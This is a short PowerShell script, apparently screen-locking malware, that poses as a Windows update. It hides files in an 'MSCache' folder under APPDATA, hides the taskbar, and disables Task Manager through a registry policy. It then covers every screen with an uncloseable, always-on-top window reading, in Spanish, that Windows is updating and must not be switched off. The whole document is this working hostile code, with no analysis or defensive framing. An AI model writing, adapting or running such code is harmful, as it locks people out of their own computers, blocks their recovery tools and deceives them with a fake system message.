$root="$env:APPDATA\MSCache"
New-Item -ItemType Directory -Force $root | Out-Null
if(Test-Path "$root\.blk"){
  $old=Get-Content "$root\.blk" -EA 0
  if($old -and (Get-Process -Id ([int]$old) -EA 0)){ exit }
}
Set-Content "$root\.blk" $PID
"$(Get-Date -f HH:mm:ss) bloqueo" | Add-Content "$env:TEMP\s.log"
Add-Type -AssemblyName System.Windows.Forms, System.Drawing
Add-Type -Namespace N -Name U -MemberDefinition '[DllImport("user32.dll")] public static extern IntPtr FindWindow(string c,string n); [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr h,int c);'
$tb=[N.U]::FindWindow("Shell_TrayWnd",$null)
if($tb -ne [IntPtr]::Zero){ [void][N.U]::ShowWindow($tb,0) }
$k="HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\System"
if(-not(Test-Path $k)){ New-Item $k -Force | Out-Null }
Set-ItemProperty $k -Name DisableTaskMgr -Value 1 -Type DWord
$f=New-Object Windows.Forms.Form
$f.FormBorderStyle='None'
$f.StartPosition='Manual'
$f.Bounds=[Windows.Forms.SystemInformation]::VirtualScreen
$f.TopMost=$true
$f.ShowInTaskbar=$false
$f.BackColor='Black'
$l=New-Object Windows.Forms.Label
$l.Dock='Fill'
$l.TextAlign='MiddleCenter'
$l.ForeColor='White'
$l.Font=(New-Object Drawing.Font('Segoe UI',22))
$l.Text="Actualizando Windows`n`nNo apague el equipo ni cierre esta ventana"
$f.Controls.Add($l)
$f.Add_FormClosing({ param($s,$e) $e.Cancel=$true })
$tm=New-Object Windows.Forms.Timer
$tm.Interval=800
$tm.Add_Tick({ $f.TopMost=$false; $f.TopMost=$true })
$tm.Start()
[Windows.Forms.Application]::Run($f)
